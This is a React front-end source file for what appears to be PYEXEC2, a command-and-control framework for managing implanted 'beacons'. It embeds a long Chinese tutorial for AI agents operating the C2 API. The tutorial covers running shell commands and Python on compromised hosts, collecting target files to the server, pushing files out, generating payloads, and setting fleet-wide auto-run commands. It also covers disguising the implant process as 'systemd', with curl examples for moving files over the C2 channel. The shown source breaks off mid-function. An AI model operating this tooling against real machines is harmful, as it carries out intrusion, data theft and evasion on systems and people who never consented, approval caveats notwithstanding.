import React, { useCallback, useEffect, useLayoutEffect, useMemo, useRef, useState } from 'react'
import CodeMirror from '@uiw/react-codemirror'
import { python } from '@codemirror/lang-python'
import { oneDark } from '@codemirror/theme-one-dark'
import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'
import remarkBreaks from 'remark-breaks'
import { sha256FileInWorker } from './sha256'

const NAV = [
  ['overview', 'Beacon', '◈'],
  ['deploy', '监听与载荷', '◉'],
  ['files', '文件管理', '▣'],
  ['ai-agent', 'AI 模式', '⌁'],
  ['notebooks', '记事本', '▤'],
  ['approvals', '审批', '◷'],
  ['plugins', '插件', '⬡'],
  ['ai-guide', 'AI 教程', '✦'],
]

const AI_GUIDE_TEXT = `PYEXEC2 AI 对接教程 v1

一、当前动态环境（由本地客户端自动填写）
- 服务端控制 API: {{SERVER_URL}}
- 服务端协议: {{SERVER_SCHEME}}
- 服务端 IP / 主机: {{SERVER_HOST}}
- 服务端端口: {{SERVER_PORT}}
- 本地 Web 客户端: {{LOCAL_WEB_URL}}
- 项目目录: {{PROJECT_DIR}}
- AI 客户端路径: {{AI_CLIENT}}
- Human Token: {{HUMAN_TOKEN}}
- AI Worker Token: {{AI_WORKER_TOKEN}}
- AI Approval Token: {{AI_APPROVAL_TOKEN}}

AI 只应访问服务端的 /api/action、/api/session、/health。
/api/action 必须携带 Authorization: Bearer <Token>。

二、Token 角色
- Human Token: {{HUMAN_TOKEN}}
  人类操作，绕过审批，拥有完整管理权限。
- AI Worker Token: {{AI_WORKER_TOKEN}}
  AI 执行操作；per_action 模式下写操作会进入审批。
- AI Approval Token: {{AI_APPROVAL_TOKEN}}
  审批 AI Worker 的操作；不能审批自己创建的操作。
- AI 使用 Human Token 会破坏审批分离，不要这样做。
- 不要输出、转发或提交 Token；Token 等同控制面钥匙。

三、请求格式
POST {{SERVER_URL}}/api/action
Authorization: Bearer {{AI_WORKER_TOKEN}}
Content-Type: application/json

请求体:
{
  "action": "beacon.list",
  "args": {}
}

成功返回:
{"status":"ok","data":...}

需要审批时返回:
{"status":"approval_required","approval":{"id":"appr_xxx",...}}

错误返回:
{"status":"error","error":"..."}

四、常用只读 Action
- server.status                 查看服务端、监听器、审批模式
- server.capabilities           查看所有 Action 与角色能力
- beacon.list                   列出 Beacon；参数 include_removed=true 可包含已移除
- beacon.show                   参数 beacon_id
- task.list                     查看任务；可传 beacon_id
- task.show                     参数 task_id
- listener.list                 查看监听器
- listener.protocols            查看传输协议
- plugin.list                   查看插件；可传 kind/platform
- group.list                    查看 Beacon 分组
- auto.global.get               查看全舰队自动命令
- approval.list                 参数 status=pending/all
- approval.pending              查看待审批
- approval.show                 参数 approval_id

五、常用写 Action
- task.create                   参数 beacon_id, plugin, args
- script.run                    参数 beacon_id, source
- task.cancel                   参数 task_id
- beacon.note                   参数 beacon_id, note
- beacon.stash                  参数 beacon_id, stashed
- group.create                  参数 name, beacon_ids, batch_tasks
- group.update                  参数 group_id, name/beacon_ids/batch_tasks
- group.delete                  参数 group_id
- group.batch_dispatch          参数 group_id, tasks
- auto.global.set               设置所有 Beacon 上线时执行的全局自动命令
- payload.generate              参数 listener_id, name, settings...
- payload.generate_registration 生成注册载荷；参数 listener_id, max_instances, settings；max_instances 为正整数，最大 4294967295
- payload.generate_onetime      生成一次性身份载荷；参数 listener_id, settings...
- onboard.rules.list            查看上线校验规则
- onboard.rules.add             添加上线校验规则
- onboard.rules.update          修改上线校验规则
- onboard.rules.delete          删除上线校验规则
- onboard.registrations.list    查看已注册实例
- file.artifact.list            查看服务端文件列表
- file.artifact.show            查看文件元数据
- file.artifact.delete          删除服务端文件
- file.ticket.list              查看文件传输 Ticket
- file.ticket.create            新增文件传输 Ticket（可为每个 Ticket 单独设置 allowed_ips）
- file.ticket.update            修改文件传输 Ticket
- file.ticket.delete            删除文件传输 Ticket
- file.ticket.delete_invalid    一键删除所有失效文件传输 Ticket
- file.settings.get             查看文件管理设置
- file.settings.set             修改文件管理设置
- data_plane.get                查看数据面监听状态、端口和 public_url
- data_plane.start              启动数据面监听
- data_plane.stop               停止数据面监听
- file.collect                  收集目标文件到服务端；参数 beacon_id, path
- file.push                     下发服务端文件到目标；参数 beacon_id, artifact_id, path
- listener.create               参数 protocol, host, port, public_host
- listener.start/restart/stop/remove
- approval.approve/reject       只能由 Human 或 AI Approval Token 调用

五-A、上线校验规则管理
- AI 可以通过 c2_action 管理“监听与载荷 → 载荷工坊 → 上线校验”里的规则。
- 先用 plugin.list kind=server 查看可用插件，过滤 manifest.onboarding=true 的插件。
- 规则字段：name、plugin、allow_pattern、deny_pattern、threshold_operator、threshold_value、enabled。
- 不再需要“校验对象”字段；校验对象由 plugin 对应的载荷端 Python 代码定义。
- 允许和拒绝正则属于同一条规则，必须同时满足：命中拒绝则失败；允许非空但未命中则失败。
- 数值阈值支持 >、>=、<、<=、==、!=；仅数值型插件使用。
- 查看规则：
  {"action":"onboard.rules.list","args":{}}
- 添加规则：
  {"action":"onboard.rules.add","args":{"name":"CPU 下限","plugin":"onboard_cpu","allow_pattern":"","deny_pattern":"","threshold_operator":">=","threshold_value":2,"enabled":true}}
- 修改规则：
  {"action":"onboard.rules.update","args":{"rule_id":"rule_xxx","enabled":false}}
- 删除规则：
  {"action":"onboard.rules.delete","args":{"rule_id":"rule_xxx"}}
- per_action 模式下 AI 添加、修改、删除规则会进入审批；拿到 approval_required 后等待人类审批，不要重复提交同一操作。
- AI 不应伪造规则执行结果；应通过 onboard.rules.list 核对修改后的实际状态。

五-B、文件管理
- /p 载荷下载、/u 文件上传、/d 文件下载共用同一个数据面监听端口。
- 数据面关闭时，载荷下载、文件上传、文件下载全部不可用；载荷生成也会被服务端拒绝。
- 生成载荷或下发 file.collect / file.push 前，AI 应先调用 data_plane.get 检查 status=listening。
- DNS 监听器创建时必须填写真实 DNS 域名；可选填写客户端使用的 DNS 解析器及端口。载荷会查询 <随机子域>.<dns_domain>，不再向 DNS 服务器的 IP 直接发送裸 UDP。
- 数据面监听网卡、端口、public_host 由文件管理最下方全局设置控制。
- 查看数据面：
  {"action":"data_plane.get","args":{}}
- 开启/修改数据面：
  {"action":"data_plane.start","args":{"host":"0.0.0.0","port":61325,"public_host":"192.0.2.10"}}
- 停止数据面：
  {"action":"data_plane.stop","args":{}}
- AI 可以完成两类目标端文件传输：
  1. file.collect：让目标 Beacon/客户端把指定本地文件上传到服务端文件管理。
  2. file.push：让目标 Beacon/客户端从服务端文件管理下载指定 artifact 到目标路径。
- AI 可以查看服务端文件列表和路径：file.artifact.list / file.artifact.show。
- 服务端文件路径字段为 storage_folder + storage_filename，页面显示为 /<storage_folder>/<storage_filename>，其中文件名统一以 .file 结尾。
- AI 可以创建上传或下载 Ticket；Ticket 不绑定 artifact_id，上传 Ticket 只给 /u/<ticket>/，下载 Ticket 只给 /d/<ticket>/。
- AI 不应把文件内容或大文件 Base64 放进模型上下文；文件传输只返回 artifact_id、大小、SHA-256、任务 ID 和状态。
- 文件管理是“监听与载荷”后的独立页面，负责服务端文件、61325 随机传输路径、IP 白名单和浏览器上传/下载。
- 文件存储由服务端生成随机 folder，实际文件名统一为“原文件名.file”。
- 上传 Ticket 只需要一个 URL：/u/<upload-ticket>/。
- 下载 Ticket 的基础 URL：/d/<download-ticket>/。
- 真实下载 URL：/d/<download-ticket>/<服务端文件列表中的随机folder>/<原文件名>.file。
- 上传时使用 PUT /u/<upload-ticket>/，并通过 X-File-Name 头提供原始文件名；服务端自动生成随机文件夹和 .file 文件名。
- 下载时使用 GET /d/<ticket>/<folder>/<filename>.file；folder 和 filename 来自服务端文件列表，文件不存在或路径非法返回 401 + 0 字节。
- Ticket 不绑定 artifact_id；上传 Ticket 上传成功后才生成 folder 和 filename，下载 Ticket 只提供下载入口，实际文件路径由调用方追加。
- 每个 Ticket 独立保存 allowed_ips；修改一个 Ticket 不影响其他 Ticket。删除 Ticket 即立即失效，没有撤销操作。
- Ticket 使用次数：max_uses=1 表示一次性；max_uses>1 表示允许使用 N 次；max_uses=0 表示无限次数。上传一个文件或下载一个文件各算一次，used_count 达到 max_uses 后 Ticket 失效。
- Ticket 有效期：ttl_seconds>0 表示在该秒数后过期；ttl_seconds=0（expires_at=0）表示无限有效期。无限次数和无限有效期是两个独立选项。
- 状态：新建且未使用时显示“成功”；使用后但未达到上限显示“已使用 x/N”；达到上限、过期或被平台判定 invalid 时显示“失效”。
- 查看文件：
  {"action":"file.artifact.list","args":{}}
- 查看单个文件：
  {"action":"file.artifact.show","args":{"artifact_id":"file_xxx"}}
- 收集目标文件到服务端（内部自动创建 upload Ticket）：
  {"action":"file.collect","args":{"beacon_id":"beacon_xxx","path":"/tmp/file.txt"}}
- 将服务端文件下发到目标（内部自动创建 download Ticket）：
  {"action":"file.push","args":{"beacon_id":"beacon_xxx","artifact_id":"file_xxx","path":"/tmp/file.txt"}}
- 新增上传 Ticket：
  {"action":"file.ticket.create","args":{"direction":"upload","max_bytes":1024,"max_uses":1,"ttl_seconds":600,"allowed_ips":["192.0.2.0/24"]}}
- 新增下载 Ticket（不绑定文件）：
  {"action":"file.ticket.create","args":{"direction":"download","max_bytes":1048576,"max_uses":3,"ttl_seconds":600,"allowed_ips":["192.0.2.0/24"]}}
- 下载 Ticket 返回 /d/<download-ticket>/。执行下载时把服务端文件列表中的 /<随机文件夹>/<原文件名>.file 追加到该 URL 后面。
- 下载 curl 示例：
  curl -fL -o "保存文件名" "http://server:61325/d/<download-ticket>/<随机文件夹>/<原文件名>.file"
- 上传 curl 示例：
  curl -fS -X PUT -H "X-File-Name: 原文件名" --data-binary @本地文件 "http://server:61325/u/<upload-ticket>/"
- 修改 Ticket：
  {"action":"file.ticket.update","args":{"ticket_id":"ft_xxx","allowed_ips":["10.0.0.0/8"],"max_uses":5,"ttl_seconds":900}}
- 删除 Ticket：
  {"action":"file.ticket.delete","args":{"ticket_id":"ft_xxx"}}
- 一键移除所有失效 Ticket：
  {"action":"file.ticket.delete_invalid","args":{}}
- 文件最大大小、有效期、失效次数、无限次数和无限有效期都在每个 Ticket 创建/编辑时单独设置；全局传输设置不再保存最大大小和 Ticket 有效期。
- 文件管理设置：
  {"action":"file.settings.get","args":{}}
  {"action":"file.settings.set","args":{"ip_allowlist":["0.0.0.0/0"],"allow_browser_upload":true,"payload_download_ip_restricted":true}}
- 61325 只接受有效随机 Ticket；错误路径、错误 Token、过期 Ticket、IP 不在白名单统一返回 401 + 0 字节。
- 浏览器上传和下载走控制面认证接口，不直接把文件内容交给 AI；AI 不应把大文件 Base64 放进模型上下文。

六、常见任务流程
1. AI 先查在线 Beacon:
   {"action":"beacon.list","args":{}}
   找到 status=online 的 beacon_id。

2. 下发一个任务:
   {
     "action":"task.create",
     "args":{
       "beacon_id":"beacon_xxx",
       "plugin":"pwd",
       "args":{}
     }
   }

3. 轮询任务直到完成:
   {"action":"task.show","args":{"task_id":"task_xxx"}}
   状态流转: queued -> dispatched -> succeeded/failed/cancelled

4. 读取结果:
   succeeded 时读取 data.output 和 data.result.data
   failed 时读取 data.error
   queued 很久表示 Beacon 未回连或离线；不要谎称已执行

七、平台命令解析
- AI 不需要写 l/w 前缀，直接下发基础命令：
  pwd, ls, cat, ps, sysinfo, whoami, env,
  mkdir, rm, mv, cp, tail, tee, dd, find, grep,
  ping, nmap, exec, python, settings, tasks, killtask, upgrade, fork, masquerade
- 服务端按 Beacon.platform 自动解析：
  Linux -> l 开头实现
  Windows -> w 开头实现
- 例如 Linux Beacon 发 cd -> 实际 lcd；Windows Beacon 发 cd -> 实际 wcd

八、常用命令参数
- pwd: {}
- ls: {"path":"/tmp"}
- cat: {"path":"/etc/hosts"}
- tail: {"path":"/var/log/syslog","lines":50}
- find: {"path":"/tmp","pattern":"*.log"}
- grep: {"path":"/tmp","pattern":"error"}
- exec: {"command":"id"}
- ping: {"host":"127.0.0.1"}
- nmap: {"host":"127.0.0.1","ports":"22,80,443"}
- tasks: {}
- killtask: {"task_id":"task_xxx"}
- settings: {"fast_interval":4,"slow_interval":20,"current_interval":7,"jitter":0.1,"finish_delay":2,"max_concurrent_tasks":3}
  settings 未提供的字段保持原值
- upgrade: {"host":"10.0.0.5","port":9001,"protocol":"tcp","key":"<base64 32字节>","token":"<可选>"}
- fork: {}
- masquerade: {"new_name":"systemd"}  # Linux：伪装当前 Beacon 进程名

九、AI 审批规则
- AI 每次调用 c2_action 必须携带 note 备注字段，简明说明“这一步要做什么、为什么做、预期结果”。
- note 仅供审批员审核，不会写入 args，不会被下发到载荷。
- 审批列表会直接显示备注；点开审批详情可同时查看备注和完整执行命令/参数。
- 审批员应检查备注与实际命令是否一致，不一致时应拒绝并返回建议。
- all_allow: AI Worker 可以直接执行写操作
- per_action: AI Worker 写操作返回 approval_required
- AI Worker 不能调用 approval.approve/reject
- AI Approval Token 可以审批 AI Worker 创建的操作
- AI Approval Token 不能审批自己创建的操作
- Human Token 可审批，也可绕过审批
- 审批后服务端才真正执行原 Action

十、全舰队自动命令与分组
- auto.global.set 设置的命令对所有 Beacon 生效，不论分组
- 自动命令在 Beacon 回连时串行执行：一条完成后再取下一条
- group.batch_dispatch 是手动批量下发，只对组内当前在线 Beacon 创建普通任务
- group.batch_tasks 不会在回连时自动执行
- 分组只负责成员管理和手动批量任务

十一、文件与载荷
- 文件读取结果可能很大，服务端会分片传输并完整重组
- 文件上传使用 file.upload_chunk，每次建议 8KB 数据
- 单次 task 下发载荷有 20KB transport 限制
- 大型文件不要放在单次 task args 中，使用分片
- payload.generate 生成的载荷只在活动载荷注册表中保留
- {{SERVER_URL}}/p/<payload-token> 是载荷下载 URL，不是 AI 控制 API

十二、安全与操作边界
- 不要把 Token 放入提示词、日志、报告或聊天内容
- 不要尝试绕过审批或使用 Human Token 冒用人类
- 不要对未授权目标执行任务
- 不要移除/修改不属于当前任务范围的 Beacon 或数据
- 发现 offline、approval_required、传输错误时要明确报告，不要假装成功
- 执行破坏性命令前先确认 beacon_id、路径和参数

十三、AI 客户端命令示例
python3 {{AI_CLIENT}} --action server.status
python3 {{AI_CLIENT}} --action beacon.list
python3 {{AI_CLIENT}} --action task.create --args '{"beacon_id":"beacon_xxx","plugin":"pwd","args":{}}'
python3 {{AI_CLIENT}} --action script.run --args '{"beacon_id":"beacon_xxx","source":"print(\"hello\")\n__result__={\"ok\":true}"}'
python3 {{AI_CLIENT}} --action task.show --args '{"task_id":"task_xxx"}'
python3 {{AI_CLIENT}} --wait-task task_xxx --timeout 60
python3 {{AI_CLIENT}} --pending
python3 {{AI_CLIENT}} --approve appr_xxx
python3 {{AI_CLIENT}} --reject appr_xxx
python3 {{AI_CLIENT}} --approve-all
python3 {{AI_CLIENT}} --list-actions

十四、可直接给 AI 的提示词模板
1. “先调用 beacon.list，找出所有 online Beacon；不要猜测 ID。然后对 beacon_xxx 下发 pwd，轮询 task.show 直到 succeeded，最后只报告实际返回结果。”
2. “对 beacon_xxx 执行 ls /tmp 和 whoami。任务必须串行，第一条完成并读取结果后再下发第二条。失败时报告真实错误。”
3. “检查当前 pending 审批列表。你是 AI Approval Token：只审批 actor 为 ai 的操作，不能审批自己创建的操作。审批前先 approval.show 查看原始 Action。”
4. “创建一个名为 DMZ 的分组，把下列 Beacon 加入：...。设置手动批量下发命令 pwd、whoami，但不要把它们设置为自动执行。”
5. “调用 auto.global.get 查看全舰队自动命令。若我提供新顺序，先确认每行命令，再调用 auto.global.set 保存。说明哪些命令会在 Beacon 上线时自动执行。”
6. “对 beacon_xxx 执行 task.create plugin=settings，仅修改 fast_interval=4 和 slow_interval=20；其他设置不要修改。完成后 task.show 核对结果。”
7. “不要执行任何写操作，先只读检查 server.status、beacon.list、task.list、approval.pending，并给出系统当前状态和风险点。”
8. “如果 task.show 返回 queued 超过预期，停止轮询并说明 Beacon 可能离线或未回连；不要声称任务已执行。”
9. “先用 beacon.list 确认 beacon_xxx 在线。然后使用 script.run 下发下面这段 Python 代码，轮询 task.show 直到结束，分别报告 output、result.data 和 error，不要修改我的代码：<粘贴 Python 代码>。”
10. “把下面 Python 代码通过 script.run 下发到 beacon_xxx。代码中的 print 是 output，__result__ 是结构化结果。若返回 approval_required，停止并告诉我需要哪个审批 Token，不要尝试自行审批。”

十五、重点：AI 如何下发 Python 代码并执行

首选 Action 是 script.run，不要把多行 Python 塞进普通 shell 命令。

正确步骤：

1. 先确认 Beacon 在线
   {"action":"beacon.list","args":{}}
   只选择 status 为 online 的 beacon_id。

2. 准备 Python 源码
   源码通过 source 字段传递。
   推荐使用 print() 产生 output，使用 __result__ 传递结构化结果。
   示例源码：
   print("hello from python")
   import os
   print("cwd=", os.getcwd())
   __result__ = {"ok": True, "cwd": os.getcwd()}

3. 调用 script.run
   {
     "action":"script.run",
     "args":{
       "beacon_id":"beacon_xxx",
       "source":"print(\"hello from python\")\nimport os\nprint(\"cwd=\", os.getcwd())\n__result__={\"ok\":True,\"cwd\":os.getcwd()}"
     }
   }

   source 是 JSON 字符串，换行必须使用 \n 转义。
   不要使用反引号包裹 JSON，不要添加 JSON 注释。

4. 记录返回的 Task ID
   script.run 成功返回任务对象，读取 data.id。
   例如 task_xxx。

5. 轮询任务直到结束
   {"action":"task.show","args":{"task_id":"task_xxx"}}
   状态：queued -> dispatched -> succeeded / failed / cancelled

6. 读取执行结果
   - 标准输出：data.output
   - 结构化结果：data.result.data
   - 回溯/异常：data.error
   - 任务状态：data.status

7. 用 AI 客户端执行同一流程
   python3 {{AI_CLIENT}} --action script.run --args '{"beacon_id":"beacon_xxx","source":"print(\"hello\")\n__result__={\"ok\":true}"}'
   python3 {{AI_CLIENT}} --wait-task task_xxx --timeout 60

curl 示例：
curl -sS -X POST {{SERVER_URL}}/api/action \
  -H "Authorization: Bearer {{AI_WORKER_TOKEN}}" \
  -H "Content-Type: application/json" \
  -d '{"action":"script.run","args":{"beacon_id":"beacon_xxx","source":"print(\"hello\")\n__result__={\"ok\":true}"}}'

重要规则：
- AI 必须先把 Beacon 确认为 online，再调用 script.run。
- Python 注释会被服务端自动剥离；不要依赖注释传递运行参数。
- script.run 是异步拉取模式，必须 task.show 轮询；不要假定调用后立即完成。
- queued 状态表示 Beacon 尚未领取任务；不能报告为已执行。
- 如果返回 approval_required，说明当前是 per_action 审批：
  * AI Worker 不能自己审批
  * 必须由另一个 AI Approval Token 或 Human 审批
  * 审批后再轮询原 Task ID
- 单次任务载荷有 20KB 传输限制。
  大代码或大文件请拆分；文件内容使用 file.upload_chunk。
- 不要在 Python 代码中尝试读取或输出 Token。
- 不要把 __result__ 设成不可 JSON 序列化对象；优先使用 dict/list/str/int/bool。
- 执行完成后必须根据实际 output/error 报告，不得编造结果。

十六、结果报告格式
建议 AI 固定输出：
- 使用的 Action
- 目标 Beacon ID
- Task ID
- 最终状态
- 实际输出摘要
- 错误（如有）
- 未执行/未确认的事项
`;

class ApprovalRequiredError extends Error {
  constructor(approval) {
    super(`需要审批：${approval?.id || ''}`)
    this.name = 'ApprovalRequiredError'
    this.approval = approval
  }
}

async function action(name, args = {}) {
  const res = await fetch('/api/action', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' },
    body: JSON.stringify({ action: name, args }),
  })
  if (res.status === 401) throw new Error('Token 无效或连接被拒绝')
  const data = await res.json()
  if (data.status === 'error') throw new Error(data.error || '操作失败')
  if (data.status === 'approval_required') throw new ApprovalRequiredError(data.approval)
  return data.data
}

function PythonEditor({ value, onChange, className = '', height = '600px' }) {
  return <div className={`code-editor ${className}`}>
    <CodeMirror
      value={value}
      height={height}
      theme={oneDark}
      extensions={[python()]}
      onChange={onChange}
      basicSetup={{ lineNumbers: true, foldGutter: true, highlightActiveLine: true, bracketMatching: true, closeBrackets: true, autocompletion: true }}
    />
  </div>
}

function Banner({ text, tone = 'info' }) {
  return <div className={`banner ${tone}`}>{text}</div>
}

function useConfirm() {
  const [request, setRequest] = useState(null)
  const confirm = useCallback((message) => new Promise(resolve => setRequest({ message, resolve })), [])
  const answer = (value) => {
    if (request?.resolve) request.resolve(value)
    setRequest(null)
  }
  const modal = request ? <div className="modal-back" onClick={() => answer(false)}><div className="modal" onClick={e => e.stopPropagation()}><div className="modal-head"><div><div className="eyebrow">CONFIRM ACTION</div><h2>确认操作</h2><p className="micro">{request.message}</p></div></div><div className="modal-actions"><button className="ghost" onClick={() => answer(false)}>取消</button><button className="primary" onClick={() => answer(true)}>确认</button></div></div></div> : null
  return [confirm, modal]
}

function Panel({ title, eyebrow, right, children, className = '' }) {
  return <section className={`panel ${className}`}>
    <div className="panel-head"><div>{eyebrow && <div className="eyebrow">{eyebrow}</div>}<h2>{title}</h2></div>{right}</div>
    {children}
  </section>
}

async function copyText(text) {
  if (navigator.clipboard && window.isSecureContext) {
    try {
      await navigator.clipboard.writeText(text)
      return true
    } catch { /* fall through to legacy clipboard */ }
  }
  const area = document.createElement('textarea')
  area.value = text
  area.setAttribute('readonly', '')
  area.style.position = 'fixed'
  area.style.opacity = '0'
  area.style.pointerEvents = 'none'
  document.body.appendChild(area)
  area.select()
  area.setSelectionRange(0, area.value.length)
  let ok = false
  try { ok = document.execCommand('copy') } catch { ok = false }
  document.body.removeChild(area)
  return ok
}

function CopyButton({ text, children = '复制' }) {
  const [state, setState] = useState('idle')
  const copy = async () => {
    const ok = await copyText(String(text || ''))
    setState(ok ? 'copied' : 'failed')
    setTimeout(() => setState('idle'), 1800)
  }
  return <button className="ghost copy-button" onClick={copy}>{state === 'copied' ? '已复制' : state === 'failed' ? '复制失败' : children}</button>
}

function Status({ status }) {
  const s = String(status || 'unknown').toLowerCase()
  return <span className={`status ${s}`}>{status || 'unknown'}</span>
}

function splitServer(server) {
  try {
    const url = new URL(server || 'http://127.0.0.1:61324')
    return { scheme: url.protocol.replace(':', '') || 'http', host: url.hostname || '127.0.0.1', port: url.port || '61324' }
  } catch {
    return { scheme: 'http', host: '127.0.0.1', port: '61324' }
  }
}

function ConfigGate({ children }) {
  const [ready, setReady] = useState(false)
  const [connected, setConnected] = useState(false)
  const [scheme, setScheme] = useState('http')
  const [host, setHost] = useState('127.0.0.1')
  const [port, setPort] = useState('61324')
  const [token, setToken] = useState('')
  const [error, setError] = useState('')
  const [busy, setBusy] = useState(false)
  useEffect(() => {
    fetch('/api/config').then(r => r.json()).then(c => {
      const parsed = splitServer(c.server)
      setScheme(parsed.scheme); setHost(parsed.host); setPort(parsed.port)
      const savedToken = sessionStorage.getItem('pyexec_token') || ''
      if (savedToken) setToken(savedToken)
      setReady(true)
    }).catch(e => { setError(e.message); setReady(true) })
  }, [])
  const connect = async (event) => {
    event.preventDefault()
    setError(''); setBusy(true)
    const server = `${scheme}://${host.trim()}:${port.trim()}`
    try {
      const check = await fetch('/api/connect', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ server, token }),
      })
      const result = await check.json()
      if (!result.ok) throw new Error(result.error || '连接失败')
      const saved = await fetch('/api/config', {
        method: 'POST', headers: { 'Content-Type': 'application/json', 'X-Client-Key': token },
        body: JSON.stringify({ server, token }),
      })
      const savedResult = await saved.json()
      if (!savedResult.ok) throw new Error(savedResult.error || '本地配置保存失败')
      sessionStorage.setItem('pyexec_token', token)
      setConnected(true)
    } catch (err) { setError(err.message) } finally { setBusy(false) }
  }
  if (!ready) return <div className="config-gate"><div className="loader">正在读取本地客户端配置…</div></div>
  if (connected) return children
  return <div className="config-gate connect-gate">
    <form className="connect-form" onSubmit={connect}>
      <div className="connect-brand"><div className="brand-mark"><span>P</span><i /></div><div><strong>PYEXEC2</strong><small>SECURE LINK TERMINAL</small></div></div>
      <div className="eyebrow">LOCAL CLIENT / CONTROL LINK</div>
      <h1>建立控制链路</h1>
      <p className="dim">Web 界面仅在本地客户端运行。输入服务端 IP、端口和 Human Token，验证通过后才进入驾驶舱。</p>
      <div className="connect-fields">
        <label>协议<select value={scheme} onChange={e => setScheme(e.target.value)}><option value="http">HTTP</option><option value="https">HTTPS</option></select></label>
        <label>服务端 IP / 主机<input value={host} onChange={e => setHost(e.target.value)} placeholder="192.0.2.10" autoFocus /></label>
        <label>端口<input value={port} onChange={e => setPort(e.target.value)} placeholder="61324" /></label>
      </div>
      <label>Token<input type="password" value={token} onChange={e => setToken(e.target.value)} placeholder="Human / AI / AI Approval Token" /></label>
      {error && <div className="banner error">{error}</div>}
      <button className="primary" disabled={busy}>{busy ? '验证连接中…' : '连接控制面'}</button>
      <div className="connect-hint">本地客户端 → {scheme}://{host || 'host'}:{port || 'port'} · UI 不会由服务端提供</div>
    </form>
  </div>
}

function CockpitHud({ beacons, tasks, listeners, approvals, status }) {
  const online = beacons.filter(b => b.status === 'online').length
  const activeTasks = tasks.filter(t => t.status === 'queued' || t.status === 'dispatched').length
  const listening = listeners.filter(l => l.status === 'listening').length
  const pending = (approvals || []).filter(a => a.status === 'pending').length
  const fleetPct = beacons.length ? Math.round(online / beacons.length * 100) : 0
  const taskPct = tasks.length ? Math.round(activeTasks / tasks.length * 100) : 0
  const listenerPct = listeners.length ? Math.round(listening / listeners.length * 100) : 0
  return <section className="cockpit-hud">
    <div className="radar-module">
      <div className="radar"><span className="radar-sweep" /><i className="blip b1" /><i className="blip b2" /><i className="blip b3" /><i className="blip b4" /></div>
      <div className="radar-copy"><span>TACTICAL LINK</span><strong>{online} ONLINE</strong><small>{beacons.length} BEACONS · {listening} LISTENERS</small></div>
    </div>
    <div className="hud-gauges">
      <div className="hud-gauge"><div className="gauge-ring" style={{ '--pct': fleetPct }}><span>{fleetPct}%</span></div><small>FLEET UPLINK</small></div>
      <div className="hud-gauge"><div className="gauge-ring" style={{ '--pct': listenerPct }}><span>{listenerPct}%</span></div><small>TRANSPORT</small></div>
      <div className="hud-gauge"><div className="gauge-ring" style={{ '--pct': taskPct }}><span>{taskPct}%</span></div><small>TASK LOAD</small></div>
    </div>
    <div className="hud-status">
      <div><span>SYS STATUS</span><strong className="hud-ok">NOMINAL</strong></div>
      <div><span>APPROVAL GATE</span><strong className={pending ? 'hud-warn' : 'hud-ok'}>{pending ? `${pending} PENDING` : 'CLEAR'}</strong></div>
      <div><span>COMMAND MODE</span><strong>{status?.approval_mode === 'per_action' ? 'PER ACTION' : 'ALL ALLOW'}</strong></div>
      <div><span>ENCRYPTION</span><strong className="hud-ok">AEAD ACTIVE</strong></div>
    </div>
  </section>
}

function Overview({ status, beacons, groups, globalAuto, tasks, listeners, approvals, openBeacon, refresh }) {
  const [showStashed, setShowStashed] = useState(false)
  const [dragBeaconId, setDragBeaconId] = useState('')
  const [dragOverBeaconId, setDragOverBeaconId] = useState('')
  const [noteTarget, setNoteTarget] = useState(null)
  const [noteText, setNoteText] = useState('')
  const [noteBusy, setNoteBusy] = useState(false)
  const [noteError, setNoteError] = useState('')
  const [fleetMsg, setFleetMsg] = useState('')
  const [groupFilter, setGroupFilter] = useState('all')
  const [selectedGroupId, setSelectedGroupId] = useState('')
  const [creatingGroup, setCreatingGroup] = useState(false)
  const [groupName, setGroupName] = useState('')
  const [groupBeaconIds, setGroupBeaconIds] = useState([])
  const [groupBatchText, setGroupBatchText] = useState('')
  const [groupMsg, setGroupMsg] = useState('')
  const [globalRows, setGlobalRows] = useState([])
  const [globalMsg, setGlobalMsg] = useState('')
  const [dragIndex, setDragIndex] = useState(-1)
  const pageRef = useRef(null)
  const pageScrollRef = useRef(0)
  const activeGroup = groups.find(g => g.id === groupFilter)
  const visibleBeacons = beacons.filter(b => !b.stashed && (groupFilter === 'all' || activeGroup?.beacon_ids?.includes(b.id)))
  const stashedBeacons = beacons.filter(b => b.stashed)
  const heartbeatAgo = (value) => {
    if (!value) return '—'
    const timestamp = Date.parse(value)
    if (Number.isNaN(timestamp)) return '—'
    const seconds = Math.max(0, Math.floor((Date.now() - timestamp) / 1000))
    if (seconds < 5) return '刚刚'
    if (seconds < 60) return `${seconds} 秒前`
    if (seconds < 3600) return `${Math.floor(seconds / 60)} 分钟前`
    if (seconds < 86400) return `${Math.floor(seconds / 3600)} 小时前`
    return `${Math.floor(seconds / 86400)} 天前`
  }

  useLayoutEffect(() => {
    const page = pageRef.current
    if (!page) return
    if (Math.abs(page.scrollTop - pageScrollRef.current) > 1) page.scrollTop = pageScrollRef.current
  }, [beacons, groups, globalAuto, tasks, listeners, approvals, status])
  const onPageScroll = (event) => { pageScrollRef.current = event.currentTarget.scrollTop }

  const loadGroupEditor = (group) => {
    setCreatingGroup(false)
    setSelectedGroupId(group?.id || '')
    setGroupName(group?.name || '')
    setGroupBeaconIds(group?.beacon_ids || [])
    setGroupBatchText((group?.batch_tasks || group?.auto_tasks || []).map(t => t.command || t.plugin).join('\n'))
    setGroupMsg('')
  }
  const startNewGroup = () => {
    setCreatingGroup(true)
    setSelectedGroupId('')
    setGroupName('新分组')
    setGroupBeaconIds([])
    setGroupBatchText('')
    setGroupMsg('')
  }
  useEffect(() => {
    if (!selectedGroupId && groups.length && !creatingGroup) loadGroupEditor(groups[0])
  }, [groups, selectedGroupId, creatingGroup])
  useEffect(() => {
    setGlobalRows((globalAuto?.tasks || []).map(task => task.command || task.plugin))
  }, [globalAuto])

  const saveGroup = async () => {
    setGroupMsg('')
    try {
      const payload = { name: groupName.trim() || '未命名分组', beacon_ids: groupBeaconIds, batch_tasks: autoTasksFromText(groupBatchText) }
      const wasCreating = !selectedGroupId || creatingGroup
      const saved = selectedGroupId ? await action('group.update', { group_id: selectedGroupId, ...payload }) : await action('group.create', payload)
      setCreatingGroup(false)
      setSelectedGroupId(saved.id)
      setGroupMsg(wasCreating ? '分组已创建' : '分组已更新')
      await refresh()
    } catch (err) { setGroupMsg(err.message) }
  }
  const deleteGroup = async () => {
    if (!selectedGroupId) return
    try {
      await action('group.delete', { group_id: selectedGroupId })
